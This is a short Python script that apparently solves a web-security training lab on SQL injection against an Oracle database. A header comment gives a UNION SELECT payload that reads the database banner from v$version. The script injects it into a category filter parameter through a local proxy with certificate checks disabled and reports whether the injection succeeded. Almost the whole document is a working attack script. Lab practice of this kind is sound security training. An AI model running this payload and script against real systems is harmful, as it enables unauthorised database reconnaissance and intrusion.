# Lab: SQL injection attack, querying the database type and version on Oracle
# payload: '+UNION+SELECT+BANNER,+NULL+FROM+v$version+--

import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "127.0.0.1:8080", "https": "127.0.0.1:8080"}

def sqli(url: str, payload: str):
    uri = "filter?category="

    session = requests.Session()
    r = session.get(url+uri+payload, proxies=proxies, verify=False)

    return "Version" in r.text

def main():
    try:
        url = sys.argv[1]
        payload = sys.argv[2]
    except IndexError:
        print("[-] Usage: <url> <payload>")
        print('[-] Example: www.example.com "1=1"')
        return

    result = sqli(url, payload)
    if result:
        print("[+] SQLi successful!")
    else:
        print("[-] SQLi failed!")
    

if __name__ == "__main__":
    main()